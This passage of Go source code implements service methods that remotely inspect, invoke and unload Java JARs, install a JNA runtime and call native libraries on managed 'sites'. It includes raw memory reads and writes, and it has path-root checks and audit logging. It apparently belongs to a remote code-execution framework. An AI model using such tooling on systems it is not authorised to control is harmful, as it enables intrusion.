		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, in.JarID, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR inspect RPC failed",
			Params:    params,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jar_inspect_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
		if errCode == "path_not_allowed" {
			pErr := &javaexec.Error{Code: "path_not_allowed", Message: firstNonEmpty(errMsg, "path outside allowed_roots")}
			target := firstNonEmpty(in.ClassName, in.ResourceName, in.JarID, action)
			s.logActivityWithDetails(ctx, actor, actName, call.site.ID, target, "deny", "path_not_allowed", &store.ActivityDetails{
				Summary:    "JAR inspect denied outside allowed_roots",
				TargetPath: target,
				Params:     params,
				AuthScope:  authScope,
				Result:     errorResultDetails(pErr),
			})
			return nil, pErr
		}
	} else if action == "list_jars" {
		if rawList, ok := resp.Data["jars"].([]any); ok {
			graph := s.refreshLoadedJarGraphFromList(call.site, call.keys, rawList)
			if len(allowedRoots) > 0 {
				filtered := make([]any, 0, len(rawList))
				for _, item := range rawList {
					entry, ok := item.(map[string]any)
					if !ok {
						continue
					}
					jid := strings.TrimSpace(ntlv.ScalarString(entry["jar_id"]))
					if jid == "" {
						continue
					}
					if s.checkJarGraphAllowedRoots(call.site.ID, jid, graph, allowedRoots) == nil {
						filtered = append(filtered, item)
					}
				}
				resp.Data["jars"] = filtered
				resp.Data["count"] = strconv.Itoa(len(filtered))
			}
		}
	}
	targetSummary := firstNonEmpty(in.ClassName, in.ResourceName, in.JarID, action)
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        action,
		Source:        firstNonEmpty(actorSource(actor, "inspect_java_code_exec"), "java_exec"),
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: targetSummary,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, targetSummary, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary:   "Inspected JAR " + targetSummary,
		Params:    params,
		AuthScope: authScope,
		Result:    map[string]any{"status": status, "action": action, "error_code": errCode},
	})
	return env, nil
}

func (s *Service) InvokeJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARInvokeInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		action = "invoke"
	}
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultSnippetTimeoutMS
	}
	if timeoutMS > javaexec.MaxSnippetTimeoutMS {
		timeoutMS = javaexec.MaxSnippetTimeoutMS
	}
	actName := "java.code_exec.jar_invoke"
	if actor.Type == "mcp" {
		actName = "mcp.invoke_java_jar"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	reqSummary := map[string]any{"action": action, "jar_id": in.JarID, "class_name": in.ClassName, "method": in.Method}
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.JarID, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR invoke rejected",
			Params:    reqSummary,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	allowedRoots := allowedRootsFromScope(authScope)
	if cerr := s.checkCachedDiskJarAllowedRoots(siteID, strings.TrimSpace(in.JarID), allowedRoots); cerr != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, strings.TrimSpace(in.JarID), "deny", "path_not_allowed", &store.ActivityDetails{
			Summary:    "JAR invoke denied outside allowed_roots",
			TargetPath: strings.TrimSpace(in.JarID),
			Params:     reqSummary,
			AuthScope:  authScope,
			Result:     errorResultDetails(cerr),
			HighRisk:   true,
		})
		return nil, cerr
	}
	trace := newPluginRunTrace()
	layerArgs := map[string]any{
		"action":     []byte(action),
		"jar_id":     []byte(strings.TrimSpace(in.JarID)),
		"timeout_ms": []byte(strconv.FormatUint(uint64(timeoutMS), 10)),
	}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	if in.ClassName != "" {
		layerArgs["class_name"] = []byte(strings.TrimSpace(in.ClassName))
	}
	if in.Method != "" {
		layerArgs["method"] = []byte(strings.TrimSpace(in.Method))
	}
	if len(in.InvokeArgs) > 0 {
		layerArgs["invoke_args"] = append([]string(nil), in.InvokeArgs...)
	} else if in.Args != "" {
		layerArgs["args"] = []byte(in.Args)
	}

	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+8*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.JarID, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR invoke denied", Params: reqSummary, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	if strings.TrimSpace(in.JarID) != "" && len(allowedRoots) > 0 && !s.isKnownAllowedJarHandle(call.site.ID, strings.TrimSpace(in.JarID), allowedRoots) {
		if _, herr := s.lookupParentJarSHAFromHost(call.ctx, call.site, call.keys, call.sess, strings.TrimSpace(in.JarID), allowedRoots); herr != nil {
			code := errorCodeOf(herr)
			s.logActivityWithDetails(ctx, actor, actName, call.site.ID, strings.TrimSpace(in.JarID), decisionForJavaExecCode(code), code, &store.ActivityDetails{
				Summary:    "JAR invoke denied or handle validation failed",
				TargetPath: strings.TrimSpace(in.JarID),
				Params:     reqSummary,
				AuthScope:  authScope,
				Result:     errorResultDetails(herr),
				HighRisk:   true,
			})
			return nil, herr
		}
	}
	trace.add("dispatch", "info", "Invoking JAR entry", reqSummary)
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, timeoutMS+4000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, in.JarID, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR invoke RPC failed",
			Params:    reqSummary,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "invocation_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
		if errCode == "path_not_allowed" {
			pErr := &javaexec.Error{Code: "path_not_allowed", Message: firstNonEmpty(errMsg, "path outside allowed_roots")}
			target := firstNonEmpty(m["class_name"], in.ClassName, in.JarID)
			s.logActivityWithDetails(ctx, actor, actName, call.site.ID, target, "deny", "path_not_allowed", &store.ActivityDetails{
				Summary:    "JAR invoke denied outside allowed_roots",
				TargetPath: target,
				Params:     reqSummary,
				AuthScope:  authScope,
				Result:     errorResultDetails(pErr),
				HighRisk:   true,
			})
			return nil, pErr
		}
		trace.add("response", "error", "JAR invocation failed", map[string]any{"error_code": errCode, "error_message": errMsg})
	} else {
		trace.add("response", "success", "JAR invocation completed", map[string]any{"result_type": m["result_type"]})
	}
	target := firstNonEmpty(m["class_name"], in.ClassName, in.JarID)
	if m["method"] != "" {
		target += "#" + m["method"]
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        action,
		Source:        actorSource(actor, "invoke_java_jar"),
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: target,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		Truncated:     m["truncated"] == "1" || m["stack_truncated"] == "1" || m["stdout_truncated"] == "1" || m["stderr_truncated"] == "1",
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(call.site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, target, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Invoked JAR " + target, Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) UnloadJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARUnloadInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.jar_unload"
	if actor.Type == "mcp" {
		actName = "mcp.unload_java_jar"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	jarID := strings.TrimSpace(in.JarID)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, jarID, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR unload rejected",
			Params:    map[string]any{"jar_id": jarID, "force": in.Force},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	trace := newPluginRunTrace()
	if jarID == "" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "jar_id is required"}
	}
	allowedRoots := allowedRootsFromScope(authScope)
	if cerr := s.checkCachedDiskJarAllowedRoots(siteID, jarID, allowedRoots); cerr != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, jarID, "deny", "path_not_allowed", &store.ActivityDetails{
			Summary:    "JAR unload denied outside allowed_roots",
			TargetPath: jarID,
			Params:     map[string]any{"jar_id": jarID, "force": in.Force},
			AuthScope:  authScope,
			Result:     errorResultDetails(cerr),
			HighRisk:   true,
		})
		return nil, cerr
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.pingTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, jarID, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR unload denied", Params: map[string]any{"jar_id": jarID, "force": in.Force}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	if len(allowedRoots) > 0 && !s.isKnownAllowedJarHandle(call.site.ID, jarID, allowedRoots) {
		if _, herr := s.lookupParentJarSHAFromHost(call.ctx, call.site, call.keys, call.sess, jarID, allowedRoots); herr != nil {
			code := errorCodeOf(herr)
			s.logActivityWithDetails(ctx, actor, actName, call.site.ID, jarID, decisionForJavaExecCode(code), code, &store.ActivityDetails{
				Summary:    "JAR unload denied or handle validation failed",
				TargetPath: jarID,
				Params:     map[string]any{"jar_id": jarID, "force": in.Force},
				AuthScope:  authScope,
				Result:     errorResultDetails(herr),
				HighRisk:   true,
			})
			return nil, herr
		}
	}
	started := time.Now()
	unloadArgs := map[string]any{
		"action": []byte("unload"),
		"jar_id": []byte(jarID),
		"force":  []byte(boolFlag(in.Force)),
	}
	applyAllowedRootsArg(unloadArgs, allowedRoots)
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JARHostLayerID, javaexec.JARPluginVer, unloadArgs, 15000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, jarID, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR unload RPC failed",
			Params:    map[string]any{"jar_id": jarID, "force": in.Force},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "unload_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
		if errCode == "path_not_allowed" {
			pErr := &javaexec.Error{Code: "path_not_allowed", Message: firstNonEmpty(errMsg, "path outside allowed_roots")}
			s.logActivityWithDetails(ctx, actor, actName, call.site.ID, jarID, "deny", "path_not_allowed", &store.ActivityDetails{
				Summary:    "JAR unload denied outside allowed_roots",
				TargetPath: jarID,
				Params:     map[string]any{"jar_id": jarID, "force": in.Force},
				AuthScope:  authScope,
				Result:     errorResultDetails(pErr),
				HighRisk:   true,
			})
			return nil, pErr
		}
	} else {
		s.forgetLoadedJarBytes(call.site.ID, jarID)
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        "unload",
		Source:        actorSource(actor, "unload_java_jar"),
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: jarID,
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(call.site.ID, env, map[string]any{"jar_id": jarID, "force": in.Force})
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, jarID, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Unloaded JAR " + jarID, Params: map[string]any{"jar_id": jarID, "force": in.Force}, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

// ==================== Phase 3: java.jna & Tools Bridge Service Methods ====================

func (s *Service) ManageJavaJNATool(ctx context.Context, actor Actor, siteID string, in JavaJNARuntimeInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		action = "status"
	}
	actName := "java.code_exec.jna_runtime"
	if actor.Type == "mcp" {
		actName = "mcp.manage_java_jna_tool"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, action, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JNA runtime action rejected",
			Params:    map[string]any{"action": action},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	trace := newPluginRunTrace()
	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, action, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JNA runtime action denied", Params: map[string]any{"action": action}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)
	started := time.Now()
	var resp *session.PluginExecResponse

	if sub, ok := strings.CutPrefix(action, "bridge_"); ok {
		toolID := strings.TrimSpace(in.ToolID)
		if toolID == "" {
			toolID = "jna"
		}
		if strings.EqualFold(toolID, "ffm") {
			if sub == "invoke" && strings.EqualFold(strings.TrimSpace(in.ToolAction), "probe") {
				layerArgs := map[string]any{"action": []byte("probe")}
				applyAllowedRootsArg(layerArgs, allowedRoots)
				resp, err = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, assets.PluginIDJavaCodeExecFfmAdapter, "1.0.0", layerArgs, 10000)
			} else {
				if sub != "has" && sub != "status" {
					kh := hex.EncodeToString(keys.Magic[:])
					s.mu.Lock()
					cur := s.pluginClients[site.ID]
					staged := cur != nil && cur.keyHash == kh && cur.ep == site.Endpoint && cur.stagedHostLayers[assets.PluginIDJavaCodeExecFfmAdapter] != ""
					s.mu.Unlock()
					if !staged {
						_, _ = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, assets.PluginIDJavaCodeExecFfmAdapter, "1.0.0", map[string]any{"action": []byte("probe")}, 10000)
					}
				}
				subArgs := map[string]any{}
				applyAllowedRootsArg(subArgs, allowedRoots)
				subArgs["tool_id"] = []byte(toolID)
				if in.ConsumerID != "" {
					subArgs["consumer_id"] = []byte(in.ConsumerID)
				}
				if in.LeaseID != "" {
					subArgs["lease_id"] = []byte(in.LeaseID)
				}
				if in.ToolAction != "" {
					subArgs["tool_action"] = []byte(in.ToolAction)
				}
				callArgsCopy := make(map[string]any, len(in.CallArgs)+2)
				maps.Copy(callArgsCopy, in.CallArgs)
				if strings.EqualFold(strings.TrimSpace(in.ToolAction), "call") {
					normalizeFFMCallArgs(callArgsCopy)
				}
				if len(allowedRoots) > 0 {
					callArgsCopy["allowed_roots"] = strings.Join(allowedRoots, "\n")
				}
				if len(callArgsCopy) > 0 {
					subArgs["call_args"] = toNTLVMap(callArgsCopy)
				}
				resp, err = s.invokeJavaExecHost(reqCtx, site, keys, pc, map[string]any{
					"action":     []byte("tools_bridge"),
					"sub_action": []byte(sub),
					"sub_args":   subArgs,
				}, 15000)
			}
		} else {
			subArgs := map[string]any{}
			applyAllowedRootsArg(subArgs, allowedRoots)
			subArgs["tool_id"] = []byte(toolID)
			if in.ConsumerID != "" {
				subArgs["consumer_id"] = []byte(in.ConsumerID)
			}
			if in.LeaseID != "" {
				subArgs["lease_id"] = []byte(in.LeaseID)
			}
			if in.ToolAction != "" {
				subArgs["tool_action"] = []byte(in.ToolAction)
			}
			if len(in.CallArgs) > 0 || len(allowedRoots) > 0 {
				callArgsCopy := make(map[string]any, len(in.CallArgs)+1)
				maps.Copy(callArgsCopy, in.CallArgs)
				if len(allowedRoots) > 0 {
					callArgsCopy["allowed_roots"] = strings.Join(allowedRoots, "\n")
				}
				if len(callArgsCopy) > 0 {
					subArgs["call_args"] = toNTLVMap(callArgsCopy)
				}
			}
			resp, err = s.invokeJavaExecHost(reqCtx, site, keys, pc, map[string]any{
				"action":     []byte("tools_bridge"),
				"sub_action": []byte(sub),
				"sub_args":   subArgs,
			}, 15000)
		}
	} else {
		memMode, merr := javaexec.NormalizeMemoryLoadMode(in.MemoryLoadMode)
		if merr != nil {
			return nil, merr
		}
		layerArgs := map[string]any{
			"action":           []byte(action),
			"memory_load_mode": []byte(memMode),
		}
		applyAllowedRootsArg(layerArgs, allowedRoots)
		if action == "install" {
			if len(allowedRoots) > 0 {
				statusArgs := map[string]any{"action": []byte("status")}
				applyAllowedRootsArg(statusArgs, allowedRoots)
				if stResp, stErr := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, statusArgs, 10000); stErr == nil && stResp != nil && stResp.OK {
					sm := ntlvStringMap(stResp.Data)
					if sm["installed"] == "1" {
						if existingDir := firstNonEmpty(sm["extract_dir"], sm["staging_dir"]); existingDir != "" {
							if cerr := javaexec.CheckAllowedRoots(existingDir, allowedRoots); cerr != nil {
								s.logActivityWithDetails(ctx, actor, actName, site.ID, existingDir, "deny", "path_not_allowed", &store.ActivityDetails{
									Summary:    "Existing JNA installation is outside allowed_roots",
									TargetPath: existingDir,
									Params:     map[string]any{"action": action, "existing_dir": existingDir},
									AuthScope:  authScope,
									Result:     map[string]any{"error_code": "path_not_allowed", "error_message": cerr.Error()},
									HighRisk:   true,
								})
								return nil, cerr
							}
						}
					}
				}
			}
			probe, perr := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
			if perr != nil {
				code := errorCodeOf(perr)
				s.logActivityWithDetails(ctx, actor, actName, site.ID, firstNonEmpty(in.StagingPath, action), decisionForJavaExecCode(code), code, &store.ActivityDetails{
					Summary:   "JNA runtime target probe failed",
					Params:    map[string]any{"action": action, "staging_path": in.StagingPath},
					AuthScope: authScope,
					Result:    errorResultDetails(perr),
					HighRisk:  true,
				})
				return nil, perr
			}
			s.maybePrestageFFMAdapter(reqCtx, site, keys, pc, probe, memMode)
			jarBytes, platID, _, jerr := assets.ResolveSlimJNAJar(probe["os_name"], probe["os_arch"])
			if jerr != nil {
				uerr := &javaexec.Error{Code: "unsupported_platform", Message: jerr.Error()}
				s.logActivityWithDetails(ctx, actor, actName, site.ID, action, "allow", uerr.Code, &store.ActivityDetails{
					Summary:   "JNA runtime platform unsupported",
					Params:    map[string]any{"action": action, "os_name": probe["os_name"], "os_arch": probe["os_arch"]},
					AuthScope: authScope,
					Result:    errorResultDetails(uerr),
					HighRisk:  true,
				})
				return nil, uerr
			}
			trace.add("artifact", "info", "Resolved slimmed JNA JAR for target platform", map[string]any{"platform_id": platID, "size_bytes": len(jarBytes)})
			if len(jarBytes) > javaexec.MaxJARInlineBytes {
				uid, uerr := s.uploadChunkedToHost(reqCtx, site, keys, pc, "jna", jarBytes, 20000)
				if uerr != nil {
					s.logActivityWithDetails(ctx, actor, actName, site.ID, action, "allow", errorCodeOf(uerr), &store.ActivityDetails{
						Summary:   "JNA runtime chunked upload failed",
						Params:    map[string]any{"action": action},
						AuthScope: authScope,
						Result:    errorResultDetails(uerr),
						HighRisk:  true,
					})
					return nil, uerr
				}
				layerArgs["upload_id"] = []byte(uid)
			} else {
				layerArgs["jna_jar_bytes"] = jarBytes
			}
			layerArgs["platform_id"] = []byte(platID)
			if strings.TrimSpace(in.StagingPath) != "" {
				layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
			} else if probe["staging_dir"] != "" {
				layerArgs["staging_dir"] = []byte(probe["staging_dir"])
			}
		} else if action == "uninstall" && in.Force {
			layerArgs["force"] = []byte("1")
		}
		resp, err = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, layerArgs, 30000)
	}
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, action, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JNA runtime RPC failed",
			Params:    map[string]any{"action": action, "force": in.Force},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jna_runtime_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJNA,
		Action:        action,
		Source:        actorSource(actor, "manage_java_jna_tool"),
		PluginID:      javaexec.JNAPluginID,
		LayerID:       javaexec.JNAAdapterLayerID,
		PluginVer:     javaexec.JNAPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: firstNonEmpty(m["platform_id"], in.LeaseID, action),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	if action != "status" && action != "bridge_status" && action != "bridge_has" {
		s.persistJavaExecHistory(site.ID, env, map[string]any{"action": action, "force": in.Force, "staging_path": in.StagingPath})
	}
	s.logActivityWithDetails(ctx, actor, actName, site.ID, action, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "JNA runtime action " + action, Params: map[string]any{"action": action, "force": in.Force}, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) InvokeJavaJNANative(ctx context.Context, actor Actor, siteID string, in JavaJNANativeInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	actName := "java.code_exec.native_library"
	if actor.Type == "mcp" {
		actName = "mcp.invoke_java_native"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeNativeExecute, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, action, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JNA native action rejected",
			Params:    map[string]any{"action": action},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	if action == "" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "action is required"}
	}
	if action == "call_once" {
		return s.invokeJavaJNACallOnce(ctx, actor, siteID, actName, authScope, in)
	}
	trace := newPluginRunTrace()
	layerArgs := map[string]any{"action": []byte(action)}
	applyAllowedRootsArg(layerArgs, allowedRootsFromScope(authScope))
	if in.Library != "" {
		layerArgs["library"] = []byte(in.Library)
	}
	if in.LibID != "" {
		layerArgs["lib_id"] = []byte(in.LibID)
	}
	if in.Symbol != "" {
		layerArgs["symbol"] = []byte(in.Symbol)
	}
	if in.CallFlags != 0 {
		layerArgs["call_flags"] = []byte(strconv.Itoa(in.CallFlags))
	}
	if in.FnID != "" {
		layerArgs["fn_id"] = []byte(in.FnID)
	}
	if in.ReturnType != "" {
		layerArgs["return_type"] = []byte(normalizeJNAArgType(in.ReturnType))
	}
	if in.ReturnLength > 0 {
		layerArgs["return_length"] = []byte(strconv.Itoa(in.ReturnLength))
	}
	if in.CaptureLastError {
		layerArgs["capture_last_error"] = []byte("1")
	}
	if len(in.NativeArgs) > 0 {
		arr := make([]any, len(in.NativeArgs))
		for i, a := range in.NativeArgs {
			arr[i] = map[string]any{
				"type":  []byte(normalizeJNAArgType(a.Type)),
				"value": []byte(formatJNAArgValue(a.Value)),
			}
		}
		layerArgs["native_args"] = arr
	}
	if in.Size > 0 {
		layerArgs["size"] = []byte(strconv.FormatInt(in.Size, 10))
	}
	if in.Wide {
		layerArgs["wide"] = []byte("1")
	}
	if in.Value != "" {
		layerArgs["value"] = []byte(in.Value)
	}
	if in.HandleID != "" {
		layerArgs["handle_id"] = []byte(in.HandleID)
	}
	if in.MemID != "" {
		layerArgs["mem_id"] = []byte(in.MemID)
	}
	if in.StrID != "" {
		layerArgs["str_id"] = []byte(in.StrID)
	}
	if in.Address != "" {
		layerArgs["address"] = []byte(in.Address)
	}
	if in.Offset != 0 {
		layerArgs["offset"] = []byte(strconv.FormatInt(in.Offset, 10))
	}
	if in.Length > 0 {
		layerArgs["length"] = []byte(strconv.Itoa(in.Length))
	}
	if in.DataB64 != "" {
		raw, _, err := javaexec.DecodeClassBytes(in.DataB64, "", javaexec.MaxJNASingleAllocBytes)
		if err != nil {
			return nil, err
		}
		layerArgs["data"] = raw
	} else if in.Hex != "" {
		layerArgs["hex"] = []byte(in.Hex)
	}

	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, action, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JNA native action denied", Params: map[string]any{"action": action}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, layerArgs, 30000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, action, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JNA native RPC failed",
			Params:    map[string]any{"action": action, "library": in.Library},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jna_native_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	target := firstNonEmpty(in.Symbol, in.Library, in.FnID, in.LibID, in.MemID, in.StrID, in.HandleID, action)
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJNA,
		Action:        action,
		Source:        actorSource(actor, "invoke_java_native"),
		PluginID:      javaexec.JNAPluginID,
		LayerID:       javaexec.JNAAdapterLayerID,
		PluginVer:     javaexec.JNAPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: target,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	if action != "list_handles" {
		s.persistJavaExecHistory(call.site.ID, env, map[string]any{"action": action, "target": target, "return_type": in.ReturnType})
	}
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, target, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "JNA native " + action + " on " + target, Params: map[string]any{"action": action, "target": target}, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

const (
	maxJNACallOnceOutBufferBytes int64 = 1048576     // 1 MiB per out_buffer/out_string
	maxJNACallOnceTotalOutBytes  int64 = 4 * 1048576 // 4 MiB total across out params in one call
	jnaMaxReadChunkBytes         int64 = 128 * 1024  // matches JavaCodeExecJnaAdapterPlugin MAX_MEMORY_READ_BYTES
	jnaOutUTF8PreviewMaxBytes          = 4096
)

func normalizeJNAArgType(raw string) string {
	t := strings.ToLower(strings.TrimSpace(raw))
	if t == "wstring" {
		return "wide_string"
	}
	return t
}

func formatJNAArgValue(v any) string {
	if v == nil {
		return ""
	}
